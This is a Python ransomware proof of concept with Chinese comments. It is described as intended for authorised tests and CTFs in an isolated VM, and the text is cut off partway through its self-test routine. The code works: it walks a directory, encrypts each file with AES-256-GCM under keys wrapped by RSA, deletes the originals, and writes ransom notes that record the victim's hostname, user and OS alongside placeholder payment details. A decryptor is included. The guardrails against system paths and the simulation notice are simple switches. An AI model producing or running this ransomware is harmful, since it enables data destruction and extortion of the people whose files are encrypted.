#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ransom_poc.py — 授权测试 / CTF 用勒索软件 PoC（只在一次性隔离 VM 内运行）

设计目标（全部为演练用途）：
  * 文件级 AES-256-GCM，每文件随机 32 字节数据密钥
  * 数据密钥由 RSA-2048-OAEP(SHA-256)“主密钥”封装（双加密）
  * 排除清单：系统目录、可执行文件后缀、node_modules/.git 等、隐藏文件
  * 单文件大小上限、最大文件数、SIGINT 停止开关、dry-run
  * 勒索信模板 + 受害者指纹（主机名 / 用户 / 文件数 / 体积 / 指纹哈希）
  * 解密器：先做 key-id 预检（防假解密器 / 错私钥），再逐文件校验
    GCM 认证标签 + 明文 SHA-256，校验通过才落盘
  * 自测：造假数据 -> 加密 -> 断言不可读 -> 错钥/篡改拒绝 -> 解密 -> 字节级一致

安全护栏（本 PoC 的默认值，非真实勒索软件行为）：
  * 拒绝把 /、/etc、/usr、/boot、/proc、/sys 等系统根作为目标
  * 实际加密必须显式 --yes；否则只打印计划
  * --backup-dir 可在加密前保留原始副本（不入 target）
  * 不联网、不持久化、不提权、不驻留、无子进程（除自测驱动 CLI 外）
  * 不实现安全擦除：原文件仅 unlink，磁盘上可能残留，便于演练恢复
"""

from __future__ import annotations

import argparse
import base64
import getpass
import hashlib
import json
import os
import platform
import secrets
import shutil
import signal
import socket
import stat
import struct
import string
import subprocess
import sys
import tempfile
import time
from datetime import datetime, timezone

from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding, rsa
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

# --------------------------------------------------------------------------- #
# 常量
# --------------------------------------------------------------------------- #

MAGIC = b"RNSPOC1\x00"
VERSION = 1
MANIFEST_NAME = "_RNSPOC_MANIFEST.json"
NOTE_PREFIX = "README_RESTORE_"
DEFAULT_MAX_SIZE = 8 * 1024 * 1024
DEFAULT_MAX_FILES = 10000
MAX_HEADER = 64 * 1024

SCRIPT_PATH = os.path.abspath(__file__)
SCRIPT_DIR = os.path.dirname(SCRIPT_PATH)

# 目标目录本身绝对禁止（精确匹配 / 其子目录也禁止）
PROTECTED_UNDER = {
    "/proc", "/sys", "/dev", "/boot", "/etc", "/bin", "/sbin",
    "/lib", "/lib64", "/lib32", "/usr", "/var", "/run", "/snap",
}
# 仅精确禁止（家目录本身；其子目录允许，例如 Desktop 下的测试目录）
PROTECTED_EXACT = {"/", os.path.expanduser("~")}

# 扫描时跳过的系统前缀（若 target 本身位于该前缀内，则该前缀不生效）
SYS_PREFIXES = sorted(PROTECTED_UNDER)

EXCLUDED_DIR_NAMES = {
    "node_modules", ".git", ".svn", ".hg", ".venv", "venv", "__pycache__",
    ".cache", ".npm", ".gradle", ".m2", "windows", "system32", "syswow64",
    "program files", "program files (x86)", "$recycle.bin",
    "system volume information", "lost+found", "proc", "sys", "dev",
}

EXCLUDED_EXTS = {
    ".exe", ".dll", ".sys", ".so", ".dylib", ".msi", ".scr", ".com",
    ".drv", ".efi", ".ocx", ".cpl", ".lnk",
}

OAEP = padding.OAEP(
    mgf=padding.MGF1(algorithm=hashes.SHA256()),
    algorithm=hashes.SHA256(),
    label=None,
)

DEFAULT_NOTE_TEMPLATE = """\
============================================================
  你的文件已被加密 / YOUR FILES HAVE BEEN ENCRYPTED
============================================================
$simulation_notice
你的文件已使用 AES-256-GCM 加密，每个文件的 AES 数据密钥由
RSA-2048 公钥封装。没有对应私钥无法恢复。
Your files were encrypted with AES-256-GCM. Each per-file key is
wrapped with RSA-2048. The matching private key is required.

-- 受害者指纹 / VICTIM FINGERPRINT -------------------------
主机名 Hostname : $hostname
用户   Username : $username
系统   OS       : $os
文件数 Files    : $file_count
总大小 Size     : $total_size_human ($total_size bytes)
事件 ID Note ID : $note_id
密钥 ID Key ID  : $key_id
指纹   Victim ID: $victim_id
时间   UTC      : $timestamp
------------------------------------------------------------

恢复方式 / HOW TO RECOVER
1. 准备私钥 master_private.pem。
2. 运行:
   python3 ransom_poc.py decrypt --target <目录> --privkey master_private.pem
3. 解密器先做 key-id 预检，再逐文件验证 GCM 认证标签与 SHA-256；
   任何一项不通过都不会写出文件。

联系 / CONTACT
Email: $contact_email
BTC  : $btc_address   （占位，仅演练 / placeholder）

不要重命名、删除或修改 .locked 文件；不要重装系统；
不要用“数据恢复工具”覆盖原数据。
Do not rename/delete/modify .locked files. Do not reinstall the OS.
============================================================
"""

CONTACT_EMAIL = "ransom-poc@example.invalid"
BTC_ADDRESS = "bc1q-poc-placeholder-not-a-real-address"


# --------------------------------------------------------------------------- #
# 基础工具
# --------------------------------------------------------------------------- #

class FormatError(Exception):
    pass


class KeyMismatch(Exception):
    pass


class IntegrityError(Exception):
    pass


def human_size(n: int) -> str:
    units = ["B", "KiB", "MiB", "GiB", "TiB"]
    x = float(n)
    for u in units:
        if x < 1024 or u == units[-1]:
            return f"{x:.0f} {u}" if u == "B" else f"{x:.1f} {u}"
        x /= 1024.0
    return f"{n} B"


def b64e(b: bytes) -> str:
    return base64.b64encode(b).decode("ascii")


def b64d(s: str) -> bytes:
    return base64.b64decode(s.encode("ascii"), validate=True)


def parse_size(text: str) -> int:
    t = text.strip().upper().replace("IB", "B")
    mult = 1
    for suf, m in (("G", 1024 ** 3), ("M", 1024 ** 2), ("K", 1024), ("B", 1)):
        if t.endswith(suf):
            mult = m
            t = t[: -len(suf)]
            break
    try:
        v = int(float(t) * mult)
    except ValueError:
        raise argparse.ArgumentTypeError(f"无法解析大小: {text!r}")
    if v < 0:
        raise argparse.ArgumentTypeError("大小不能为负")
    return v


def utc_now() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def get_user() -> str:
    try:
        return getpass.getuser()
    except Exception:
        return os.environ.get("USER", "unknown")


def is_within(path: str, root: str) -> bool:
    try:
        p = os.path.realpath(path)
        r = os.path.realpath(root)
    except OSError:
        return False
    return p == r or p.startswith(r + os.sep)


def safety_check_target(target: str, script_guard: bool, force: bool) -> None:
    """拒绝明显危险的目标目录。任何 --force 都不能绕过系统目录保护。"""
    real = os.path.realpath(target)
    if not os.path.isdir(real):
        raise SystemExit(f"[FATAL] 目标不是目录: {target}")
    if real in PROTECTED_EXACT:
        raise SystemExit(
            f"[FATAL] 拒绝以 {real} 为目标（系统根 / 家目录本身）。"
            " 请指定一个专用的演练子目录。"
        )
    for p in PROTECTED_UNDER:
        if real == p or real.startswith(p + os.sep):
            raise SystemExit(f"[FATAL] 拒绝以系统目录 {real} 为目标。")
    if script_guard and not force:
        if SCRIPT_PATH == real or SCRIPT_PATH.startswith(real + os.sep):
            raise SystemExit(
                f"[FATAL] 目标 {real} 包含本工具自身；拒绝执行（确需如此请加 --force）。"
            )


def atomic_write(path: str, data: bytes, mode: int | None = None,
                 mtime_ns: int | None = None) -> None:
    d = os.path.dirname(path) or "."
    os.makedirs(d, exist_ok=True)
    fd, tmp = tempfile.mkstemp(prefix=".rnspoc-", dir=d)
    try:
        with os.fdopen(fd, "wb") as fh:
            fh.write(data)
            fh.flush()
            os.fsync(fh.fileno())
        if mode is not None:
            os.chmod(tmp, mode & 0o7777)
        os.replace(tmp, path)
        if mtime_ns:
            os.utime(path, ns=(mtime_ns, mtime_ns))
    except BaseException:
        try:
            os.unlink(tmp)
        except OSError:
            pass
        raise


# --------------------------------------------------------------------------- #
# 密钥管理
# --------------------------------------------------------------------------- #

def load_public(path: str):
    with open(path, "rb") as fh:
        return serialization.load_pem_public_key(fh.read())


def load_private(path: str, passphrase: str | None):
    with open(path, "rb") as fh:
        data = fh.read()
    pw = passphrase.encode() if passphrase else None
    return serialization.load_pem_private_key(data, password=pw)


def key_id(pub) -> str:
    der = pub.public_bytes(
        serialization.Encoding.DER,
        serialization.PublicFormat.SubjectPublicKeyInfo,
    )
    return hashlib.sha256(der).hexdigest()[:16]


def cmd_keygen(args) -> int:
    out = os.path.abspath(args.out_dir)
    os.makedirs(out, exist_ok=True)
    priv_path = os.path.join(out, "master_private.pem")
    pub_path = os.path.join(out, "master_public.pem")
    if not args.force and (os.path.exists(priv_path) or os.path.exists(pub_path)):
        print(f"[FATAL] {out} 下已存在密钥，加 --force 覆盖", file=sys.stderr)
        return 2

    private = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    if args.passphrase:
        enc = serialization.BestAvailableEncryption(args.passphrase.encode())
    else:
        enc = serialization.NoEncryption()

    priv_pem = private.private_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PrivateFormat.PKCS8,
        encryption_algorithm=enc,
    )
    pub_pem = private.public_key().public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo,
    )

    fd = os.open(priv_path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "wb") as fh:
        fh.write(priv_pem)
    with open(pub_path, "wb") as fh:
        fh.write(pub_pem)
    os.chmod(priv_path, 0o600)
    os.chmod(pub_path, 0o644)

    kid = key_id(private.public_key())
    print(f"[+] 私钥: {priv_path} (chmod 600)")
    print(f"[+] 公钥: {pub_path}")
    print(f"[+] key id: {kid}")
    return 0


# --------------------------------------------------------------------------- #
# 头部 / 编解码
# --------------------------------------------------------------------------- #

def core_aad(core: dict) -> bytes:
    return MAGIC + json.dumps(
        core, sort_keys=True, separators=(",", ":"), ensure_ascii=True
    ).encode("utf-8")


def encrypt_blob(data: bytes, pub, kid: str, rel: str, st: os.stat_result) -> bytes:
    file_key = secrets.token_bytes(32)
    nonce = secrets.token_bytes(12)
    wrapped = pub.encrypt(file_key, OAEP)

    core = {
        "v": VERSION,
        "alg": "AES-256-GCM+RSA-2048-OAEP-SHA256",
        "kid": kid,
        "name": b64e(os.fsencode(rel)),
        "size": len(data),
        "sha256": hashlib.sha256(data).hexdigest(),
        "nonce": b64e(nonce),
        "wrapped": b64e(wrapped),
        "mtime_ns": int(st.st_mtime_ns),
        "mode": stat.S_IMODE(st.st_mode),
    }
    aad = core_aad(core)
    ct_tag = AESGCM(file_key).encrypt(nonce, data, aad)
    ct, tag = ct_tag[:-16], ct_tag[-16:]

    envelope = json.dumps(
        {"core": core, "tag": b64e(tag)},
        sort_keys=True,
        separators=(",", ":"),
    ).encode("utf-8")
    if len(envelope) > MAX_HEADER:
        raise FormatError("头部过大")
    return MAGIC + struct.pack(">I", len(envelope)) + envelope + ct


def parse_envelope(raw: bytes) -> tuple[dict, bytes, bytes]:
    if len(raw) < 12 or not raw.startswith(MAGIC):
        raise FormatError("magic 不匹配，不是本工具的 .locked 文件")
    (hlen,) = struct.unpack(">I", raw[8:12])
    if hlen <= 0 or hlen > MAX_HEADER or 12 + hlen > len(raw):
        raise FormatError("头部长度非法")
    env = json.loads(raw[12:12 + hlen].decode("utf-8"))
    core = env["core"]
    tag = b64d(env["tag"])
    if len(tag) != 16:
        raise FormatError("GCM tag 长度非法")
    body = raw[12 + hlen:]
    required = {"v", "kid", "name", "size", "sha256", "nonce", "wrapped"}
    if not required.issubset(core):
        raise FormatError("头部字段缺失")
    return core, tag, body


def read_core_from_file(path: str) -> dict:
    with open(path, "rb") as fh:
        pre = fh.read(12)
        if len(pre) != 12 or not pre.startswith(MAGIC):
            raise FormatError("magic 不匹配")
        (hlen,) = struct.unpack(">I", pre[8:12])
        if hlen <= 0 or hlen > MAX_HEADER:
            raise FormatError("头部长度非法")
        raw = fh.read(hlen)
    if len(raw) != hlen:
        raise FormatError("头部被截断")
    core = json.loads(raw.decode("utf-8"))["core"]
    if "kid" not in core:
        raise FormatError("缺少 key id")
    return core


def decrypt_blob(raw: bytes, priv, expected_kid: str):
    core, tag, body = parse_envelope(raw)
    if core.get("v") != VERSION:
        raise FormatError(f"不支持的版本: {core.get('v')}")
    if core.get("kid") != expected_kid:
        raise KeyMismatch(
            f"key id mismatch: file={core.get('kid')} priv={expected_kid}"
        )
    aad = core_aad(core)
    try:
        file_key = priv.decrypt(b64d(core["wrapped"]), OAEP)
    except Exception as exc:
        raise IntegrityError(f"RSA 密钥解封失败: {exc}") from exc
    try:
        pt = AESGCM(file_key).decrypt(b64d(core["nonce"]), body + tag, aad)
    except Exception as exc:
        raise IntegrityError(f"GCM 认证失败（密文/头部被篡改或密钥不对）: {exc}") from exc
    if hashlib.sha256(pt).hexdigest() != core["sha256"]:
        raise IntegrityError("明文 SHA-256 与头部记录不一致")
    if len(pt) != int(core["size"]):
        raise IntegrityError("明文长度与头部记录不一致")
    rel = os.fsdecode(b64d(core["name"]))
    return pt, core, rel


def safe_dest(target: str, rel: str) -> str | None:
    if not rel or os.path.isabs(rel):
        return None
    parts = rel.split(os.sep)
    if any(p in ("", ".", "..") for p in parts):
        return None
    base = os.path.normpath(os.path.abspath(target))
    dest = os.path.normpath(os.path.join(base, rel))
    if not dest.startswith(base + os.sep):
        return None
    return dest


# --------------------------------------------------------------------------- #
# 扫描 / 排除策略
# --------------------------------------------------------------------------- #

class Policy:
    def __init__(self, max_size: int, max_files: int, include_hidden: bool,
                 sys_prefixes: list[str]):
        self.max_size = max_size
        self.max_files = max_files
        self.include_hidden = include_hidden
        self.sys_prefixes = sys_prefixes


def effective_sys_prefixes(target_real: str) -> list[str]:
    out = []
    for p in SYS_PREFIXES:
        if target_real == p or target_real.startswith(p + os.sep):
            continue  # target 本身在该前缀内，不能把它整个排掉
        out.append(p)
    return out


def under_sys(path: str, prefixes: list[str]) -> bool:
    rp = os.path.realpath(path)
    return any(rp == p or rp.startswith(p + os.sep) for p in prefixes)


def collect(root: str, policy: Policy):
    root_real = os.path.realpath(root)
    cands: list[tuple[str, str, os.stat_result]] = []
    skipped: dict[str, int] = {}
    samples: list[str] = []
    errors: list[str] = []

    def skip(reason: str, rel: str) -> None:
        skipped[reason] = skipped.get(reason, 0) + 1
        if len(samples) < 40:
            samples.append(f"{reason}: {rel}")

    for dirpath, dirnames, filenames in os.walk(
        root_real, topdown=True, followlinks=False
    ):
        if len(cands) >= policy.max_files:
            skip("max_files", ".")
            break

        keep_dirs = []
        for d in sorted(dirnames):
            full = os.path.join(dirpath, d)
            rel = os.path.relpath(full, root_real)
            reason = None
            if os.path.islink(full):
                reason = "symlink_dir"
            elif not policy.include_hidden and d.startswith("."):
                reason = "hidden_dir"
            elif d.lower() in EXCLUDED_DIR_NAMES:
                reason = "excluded_dir"
            elif under_sys(full, policy.sys_prefixes):
                reason = "system_dir"
            if reason:
                skip(reason, rel)
            else:
                keep_dirs.append(d)
        dirnames[:] = keep_dirs

        for name in sorted(filenames):
            full = os.path.join(dirpath, name)
            rel = os.path.relpath(full, root_real)
            try:
                st = os.lstat(full)
            except OSError as exc:
                errors.append(f"{rel}: {exc}")
                continue

            if stat.S_ISLNK(st.st_mode):
                skip("symlink_file", rel)
                continue
            if not stat.S_ISREG(st.st_mode):
                skip("non_regular", rel)
                continue
            if not policy.include_hidden and name.startswith("."):
                skip("hidden_file", rel)
                continue
            if name == MANIFEST_NAME or name.startswith(NOTE_PREFIX):
                skip("own_artifact", rel)
                continue
            if name.lower().endswith(".locked"):
                skip("already_locked", rel)
                continue
            if os.path.splitext(name)[1].lower() in EXCLUDED_EXTS:
                skip("excluded_ext", rel)
                continue
            if st.st_size > policy.max_size:
                skip("oversize", rel)
                continue
            if under_sys(full, policy.sys_prefixes):
                skip("system_file", rel)
                continue
            if not is_within(full, root_real):
                skip("outside", rel)
                continue
            if len(cands) >= policy.max_files:
                skip("max_files", rel)
                continue
            cands.append((full, rel, st))

    return cands, skipped, samples, errors


# --------------------------------------------------------------------------- #
# 勒索信
# --------------------------------------------------------------------------- #

def load_template(explicit: str | None) -> str:
    if explicit:
        with open(explicit, "r", encoding="utf-8") as fh:
            return fh.read()
    sibling = os.path.join(SCRIPT_DIR, "note_template.txt")
    if os.path.exists(sibling):
        with open(sibling, "r", encoding="utf-8") as fh:
            return fh.read()
    return DEFAULT_NOTE_TEMPLATE


def fingerprint(note_id: str, file_count: int, total_bytes: int) -> dict:
    hostname = socket.gethostname() or "unknown-host"
    username = get_user()
    victim_id = hashlib.sha256(
        f"{hostname}|{username}|{note_id}".encode("utf-8", "surrogateescape")
    ).hexdigest()[:16]
    return {
        "hostname": hostname,
        "username": username,
        "os": f"{platform.system()} {platform.release()} {platform.machine()}".strip(),
        "file_count": file_count,
        "total_bytes": total_bytes,
        "note_id": note_id,
        "victim_id": victim_id,
        "timestamp": utc_now(),
    }


def render_note(template: str, fp: dict, simulation: bool) -> str:
    notice = (
        "[SIMULATION / 演练] 本文件由隔离 VM 内的安全 PoC 生成；"
        "不会监控付款，也没有任何数据离开本机。\n"
        if simulation else ""
    )
    vals = {
        "hostname": fp["hostname"],
        "username": fp["username"],
        "os": fp["os"],
        "file_count": str(fp["file_count"]),
        "total_size": str(fp["total_bytes"]),
        "total_size_human": human_size(fp["total_bytes"]),
        "note_id": fp["note_id"],
        "key_id": fp.get("key_id", ""),
        "victim_id": fp["victim_id"],
        "timestamp": fp["timestamp"],
        "contact_email": CONTACT_EMAIL,
        "btc_address": BTC_ADDRESS,
        "simulation_notice": notice,
    }
    body = string.Template(template).safe_substitute(vals)
    if not body.endswith("\n"):
        body += "\n"
    return body


# --------------------------------------------------------------------------- #
# encrypt
# --------------------------------------------------------------------------- #

STOP = False


def _sig_handler(signum, frame):
    global STOP
    STOP = True
    print("\n[!] 收到中断信号：完成当前文件后停止（已加密文件可正常解密）。",
          file=sys.stderr)


def cmd_encrypt(args) -> int:
    global STOP
    target = os.path.abspath(args.target)
    safety_check_target(target, script_guard=True, force=args.force)

    backup_dir = os.path.abspath(args.backup_dir) if args.backup_dir else None
    if backup_dir and is_within(backup_dir, target):
        print("[FATAL] --backup-dir 不能位于 target 内（否则副本也会被加密）",
              file=sys.stderr)
        return 2

    try:
        pub = load_public(args.pubkey)
    except Exception as exc:
        print(f"[FATAL] 公钥加载失败: {exc}", file=sys.stderr)
        return 2
    kid = key_id(pub)

    policy = Policy(
        max_size=args.max_size,
        max_files=args.max_files,
        include_hidden=args.include_hidden,
        sys_prefixes=effective_sys_prefixes(os.path.realpath(target)),
    )
    cands, skipped, samples, errors = collect(target, policy)
    total_bytes = sum(st.st_size for _, _, st in cands)

    print(f"[*] target     : {target}")
    print(f"[*] key id     : {kid}")
    print(f"[*] policy     : max_size={human_size(policy.max_size)} "
          f"max_files={policy.max_files} "
          f"hidden={'include' if policy.include_hidden else 'exclude'}")
    print(f"[*] candidates : {len(cands)} files, {human_size(total_bytes)}")
    if skipped:
        print("[*] skipped    : " + ", ".join(
            f"{k}={v}" for k, v in sorted(skipped.items())))
    for line in samples[:12]:
        print(f"      - {line}")
    if len(samples) > 12:
        print(f"      ... ({len(samples) - 12} more samples)")
    if errors:
        print(f"[!] walk errors: {len(errors)}")
        for e in errors[:5]:
            print(f"      ! {e}")

    if args.verbose:
        for full, rel, st in cands[:50]:
            print(f"      + {rel}  ({st.st_size} B)")
        if len(cands) > 50:
            print(f"      ... +{len(cands) - 50} more")

    if args.dry_run or not args.yes:
        print("\n[i] 未修改任何文件。")
        if not args.dry_run:
            print("[i] 确认目标无误后加 --yes 执行加密。")
            return 2
        return 0

    template = load_template(args.note_template)
    note_id = "RN-" + secrets.token_hex(4).upper()
    started = time.time()
    deadline = started + args.stop_after if args.stop_after else None

    signal.signal(signal.SIGINT, _sig_handler)
    signal.signal(signal.SIGTERM, _sig_handler)

    successes: list[dict] = []
    failures: list[str] = []
    interrupted = False

    for full, rel, st in cands:
        if STOP:
            interrupted = True
            break
        if deadline and time.time() > deadline:
            interrupted = True
            print("[!] 达到 --stop-after 时限，停止。", file=sys.stderr)
            break
        try:
            live = os.stat(full)
            if live.st_size > policy.max_size:
                skipped["oversize"] = skipped.get("oversize", 0) + 1
                continue
            data = open(full, "rb").read()

            if backup_dir:
                dst = os.path.join(backup_dir, rel)
                os.makedirs(os.path.dirname(dst) or backup_dir, exist_ok=True)
                shutil.copy2(full, dst)

            blob = encrypt_blob(data, pub, kid, rel, live)
            atomic_write(full + ".locked", blob, mode=stat.S_IMODE(live.st_mode))
            try:
                os.unlink(full)
            except OSError as exc:
                failures.append(f"{rel}: 加密成功但删除原文件失败: {exc}")
            successes.append({
                "rel_b64": b64e(os.fsencode(rel)),
                "size": len(data),
                "sha256": hashlib.sha256(data).hexdigest(),
                "locked_b64": b64e(os.fsencode(rel + ".locked")),
            })
            if args.verbose:
                print(f"      [ok] {rel} -> {rel}.locked ({len(data)} B)")
        except Exception as exc:
            failures.append(f"{rel}: {exc}")
            print(f"[FAIL] {rel}: {exc}", file=sys.stderr)

    total_done = sum(s["size"] for s in successes)
    fp = fingerprint(note_id, len(successes), total_done)
    fp["key_id"] = kid

    if successes:
        body = render_note(template, fp, args.simulation)
        note_name = f"{NOTE_PREFIX}{note_id}.txt"
        atomic_write(os.path.join(target, note_name), body.encode("utf-8"), 0o644)
        note_count = 1
        if args.note_per_dir:
            dirs = set()
            for s in successes:
                rel = os.fsdecode(b64d(s["rel_b64"]))
                dirs.add(os.path.dirname(rel))
            for d in sorted(dirs):
                if not d:
                    continue
                p = os.path.join(target, d, note_name)
                atomic_write(p, body.encode("utf-8"), 0o644)
                note_count += 1
        print(f"[+] 勒索信: {note_count} 份（模板 + 指纹 note_id={note_id}）")
    else:
        print("[!] 没有文件被加密，未生成勒索信。", file=sys.stderr)

    manifest = {
        "tool": "ransom_poc.py",
        "version": VERSION,
        "note_id": note_id,
        "fingerprint": fp,
        "target": target,
        "started_utc": datetime.fromtimestamp(
            started, timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "finished_utc": utc_now(),
        "interrupted": interrupted,
        "files": successes,
        "skipped": skipped,
        "failures": failures[:200],
    }
    atomic_write(
        os.path.join(target, MANIFEST_NAME),
        json.dumps(manifest, ensure_ascii=False, indent=2).encode("utf-8"),
        0o644,
    )

    elapsed = time.time() - started
    print("\n[=] 汇总")
    print(f"    加密成功 : {len(successes)} / {len(cands)}  "
          f"({human_size(total_done)})")
    print(f"    失败     : {len(failures)}")
    print(f"    跳过     : {sum(skipped.values())} 项（见上）")
    print(f"    用时     : {elapsed:.2f}s")
    print(f"    note_id  : {note_id}")
    if failures:
        for f in failures[:10]:
            print(f"      ! {f}")
    return 130 if interrupted else (0 if not failures else 1)


# --------------------------------------------------------------------------- #
# decrypt / verify
# --------------------------------------------------------------------------- #

def collect_locked(root: str) -> list[str]:
    out = []
    for dirpath, dirnames, filenames in os.walk(root, topdown=True, followlinks=False):
        dirnames[:] = [
            d for d in dirnames
            if not os.path.islink(os.path.join(dirpath, d))
        ]
        for name in filenames:
            full = os.path.join(dirpath, name)
            if name.endswith(".locked") and not os.path.islink(full) \
                    and os.path.isfile(full):
                out.append(full)
    return sorted(out)


def remove_artifacts(target: str) -> int:
    removed = 0
    for dirpath, dirnames, filenames in os.walk(target):
        for name in filenames:
            if name == MANIFEST_NAME or (
                name.startswith(NOTE_PREFIX) and name.endswith(".txt")
            ):
                try:
                    os.unlink(os.path.join(dirpath, name))
                    removed += 1
                except OSError:
                    pass
    return removed


def _decrypt_target(target: str, priv, kid: str, write: bool, overwrite: bool,
                    verbose: bool, remove_notes: bool) -> int:
    paths = collect_locked(target)
    if not paths:
        print("[i] 未找到 .locked 文件。")
        return 0

    print(f"[*] target     : {target}")
    print(f"[*] key id     : {kid}")
    print(f"[*] locked     : {len(paths)} files")
    print(f"[*] mode       : {'DECRYPT' if write else 'VERIFY (no writes)'}")

    # ---- 预检：key id 必须全部匹配，否则一个字节都不写 ----
    mismatch: list[tuple[str, str]] = []
    bad_header: list[tuple[str, str]] = []
    for p in paths:
        try:
            core = read_core_from_file(p)
            if core.get("kid") != kid:
                mismatch.append((p, str(core.get("kid"))))
        except Exception as exc:
            bad_header.append((p, str(exc)))

    if mismatch:
        sample_p, sample_kid = mismatch[0]
        print(f"[FATAL] 密钥 ID 不匹配 (key id mismatch)：私钥 kid={kid}，"
              f"文件 kid={sample_kid}")
        print(f"        例: {os.path.relpath(sample_p, target)}")
        print(f"        共 {len(mismatch)}/{len(paths)} 个文件不属于该私钥。")
        print("        这不是此批文件对应的私钥/解密器；已中止，未写入任何文件。")
        return 3

    ok = failed = skipped = 0
    for p in paths:
        rel_display = os.path.relpath(p, target)
        try:
            with open(p, "rb") as fh:
                raw = fh.read()
            pt, core, rel = decrypt_blob(raw, priv, kid)
            dest = safe_dest(target, rel)
            if dest is None:
                raise FormatError(f"非法的相对路径: {rel!r}")
            if write:
                if os.path.exists(dest) and not overwrite:
                    skipped += 1
                    print(f"[SKIP] {rel}: 目标已存在（加 --overwrite 覆盖）")
                    continue
                atomic_write(dest, pt, int(core.get("mode", 0o600)),
                             int(core.get("mtime_ns", 0)) or None)
                os.unlink(p)
            ok += 1
            if verbose:
                print(f"      [ok] {rel} ({len(pt)} B)")
        except KeyMismatch as exc:
            failed += 1
            print(f"[FAIL] {rel_display}: {exc}")
        except Exception as exc:
            failed += 1
            print(f"[FAIL] {rel_display}: {exc}")

    if bad_header:
        print(f"[!] 无法解析的头部: {len(bad_header)}")
        for p, e in bad_header[:5]:
            print(f"      ! {os.path.relpath(p, target)}: {e}")

    removed = 0
    if write and failed == 0 and skipped == 0 and remove_notes:
        removed = remove_artifacts(target)

    print("\n[=] 汇总")
    if write:
        print(f"    恢复成功 : {ok}")
        print(f"    失败     : {failed}")
        print(f"    跳过     : {skipped}")
        print(f"    清理文件 : {removed}（勒索信 / manifest）")
    else:
        print(f"    可恢复   : {ok}")
        print(f"    失败     : {failed}")
        print("    （verify 模式不写盘）")

    if failed or skipped or bad_header:
        return 1
    return 0


def cmd_decrypt(args) -> int:
    target = os.path.abspath(args.target)
    safety_check_target(target, script_guard=False, force=True)
    try:
        priv = load_private(args.privkey, args.passphrase)
    except Exception as exc:
        print(f"[FATAL] 私钥加载失败: {exc}", file=sys.stderr)
        return 2
    kid = key_id(priv.public_key())
    write = not args.dry_run
    return _decrypt_target(target, priv, kid, write=write,
                           overwrite=args.overwrite, verbose=args.verbose,
                           remove_notes=not args.keep_notes)


def cmd_verify(args) -> int:
    target = os.path.abspath(args.target)
    safety_check_target(target, script_guard=False, force=True)
    try:
        priv = load_private(args.privkey, args.passphrase)
    except Exception as exc:
        print(f"[FATAL] 私钥加载失败: {exc}", file=sys.stderr)
        return 2
    kid = key_id(priv.public_key())
    return _decrypt_target(target, priv, kid, write=False, overwrite=False,
                           verbose=args.verbose, remove_notes=False)


# --------------------------------------------------------------------------- #
# 自测
# --------------------------------------------------------------------------- #

def _snapshot(root: str) -> dict:
    out = {}
    for dirpath, dirnames, filenames in os.walk(root):
        dirnames[:] = [d for d in dirnames if not os.path.islink(os.path.join(dirpath, d))]
        for name in filenames:
            p = os.path.join(dirpath, name)
            rel = os.path.relpath(p, root)
            if os.path.islink(p):
                out[rel] = {"kind": "link", "target": os.readlink(p)}
                continue
            st = os.stat(p)
            data = open(p, "rb").read()
            out[rel] = {
                "kind": "file",
                "sha256": hashlib.sha256(data).hexdigest(),
                "size": len(data),
                "data": data,
                "mode": stat.S_IMODE(st.st_mode),
                "mtime": int(st.st_mtime),
            }
    return out


def cmd_selftest(args) -> int:
    outdir = os.path.abspath(args.workdir or SCRIPT_DIR)
    os.makedirs(outdir, exist_ok=True)
    work = tempfile.mkdtemp(prefix="_selftest_", dir=outdir)
    victim = os.path.join(work, "victim")
    keys = os.path.join(work, "keys")
    wrong_keys = os.path.join(work, "wrongkeys")
    backups = os.path.join(work, "backups")
    tamper = os.path.join(work, "tamper")
    os.makedirs(victim)

    results: list[tuple[str, bool, str]] = []

    def check(name: str, cond: bool, detail: str = "") -> None:
        results.append((name, bool(cond), detail))
        tag = "PASS" if cond else "FAIL"
        print(f"[{tag}] {name}" + (f" — {detail}" if detail else ""), flush=True)

    def run_cli(extra: list[str], timeout: int = 300):
        cmd = [sys.executable, SCRIPT_PATH] + extra
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout,
                           cwd=outdir)
        return p.returncode, (p.stdout or "") + (p.stderr or "")

    marker = "TOPSECRET-" + secrets.token_hex(8)
    marker_b = marker.encode()
    big_marker = b"BIGFILE-" + marker_b

    def write(rel: str, data: bytes, mode: int | None = None) -> str:
        p = os.path.join(victim, rel)
        d = os.path.dirname(p)
        if d:
            os.makedirs(d, exist_ok=True)
        with open(p, "wb") as fh:
            fh.write(data)
        if mode is not None:
            os.chmod(p, mode)
        return p

    # ---- 造假数据 ----
    write("docs/report.txt", f"quarterly report\n{marker}\n".encode(), 0o640)
    write("docs/empty.txt", b"")
    write("docs/one.byte", b"\x00")
    write("docs/note.md", b"# notes\nsome text\n")
    write("docs/.hidden_in_docs", b"hidden file")
    write("media/small.bin", secrets.token_bytes(32 * 1024))
    write("media/big_over_cap.bin", big_marker + secrets.token_bytes(256 * 1024))
    write("nested/a/b/c/deep.dat", b"DEEP-" + marker_b + b"\n")
    write("a b & c.txt", b"spaces and symbols\n")
    write("秘密-данные-🎯.txt", "内容 unicode 文件名\n".encode("utf-8"))
    write(".hidden_secret", b"hidden")
    write("malware.exe", b"MZ fake executable")
    write("node_modules/pkg/index.js", b"console.log(1)")
    write(".git/config", b"[core]\n")
    write("win/System32/drivers/x.sys", b"fake driver")
    os.symlink("/etc/hostname", os.path.join(victim, "outside_link.txt"))
    os.utime(os.path.join(victim, "docs/report.txt"), (1600000000, 1600000000))

    included = [
        "docs/report.txt", "docs/empty.txt", "docs/one.byte", "docs/note.md",
        "media/small.bin", "nested/a/b/c/deep.dat",
        "a b & c.txt", "秘密-данные-🎯.txt",
    ]
    excluded = [
        ".hidden_secret", "docs/.hidden_in_docs", "malware.exe",
        "node_modules/pkg/index.js", ".git/config",
        "win/System32/drivers/x.sys", "media/big_over_cap.bin",
    ]
    orig = _snapshot(victim)
